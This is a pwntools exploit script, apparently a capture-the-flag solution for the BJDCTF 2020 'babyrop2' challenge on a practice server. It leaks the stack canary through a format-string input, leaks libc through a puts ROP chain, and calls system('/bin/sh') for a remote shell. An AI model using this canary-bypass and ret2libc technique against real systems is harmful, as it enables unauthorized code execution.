from pwn import *
from LibcSearcher import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node4.anna.nssctf.cn', '26931')
elf = ELF(r'E:\ctf\pwn\[BJDCTF 2020]babyrop2\pwn')

# gift	.text	0000000000400814	00000073	00000018		R	.	.	.	.	.	B	.	.	.
gift_ = 0x400814
# vuln	.text	0000000000400887	00000053	00000028		R	.	.	.	.	.	B	T	.	.
vuln_ = 0x400887
pop_rdi_ = 0x400993
ret_ = 0x4005f9
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']

p.sendlineafter(b'help u!\n', b'%7$p')
canary = int(p.recvline(), 16)
print(hex(canary))


payload = flat(b'a' * (0x20 - 0x8), p64(canary), p64(ret_), p64(pop_rdi_), p64(puts_got), p64(puts_plt), p64(vuln_))
p.sendlineafter(b'u story!\n', payload)

puts_addr = u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
print(hex(puts_addr))

libc = LibcSearcher('puts', puts_addr) # libc6_2.23-0ubuntu10_amd64
libc_base = puts_addr - libc.dump('puts')
print(hex(libc_base))

system_ = libc_base + libc.dump('system')
str_bin_sh_ = libc_base + libc.dump('str_bin_sh')
print(hex(system_))
print(hex(str_bin_sh_))

payload2 = flat(b'a' * (0x20 - 0x8), p64(canary), p64(ret_), p64(pop_rdi_), p64(str_bin_sh_), p64(system_))
p.sendline(payload2)

p.interactive()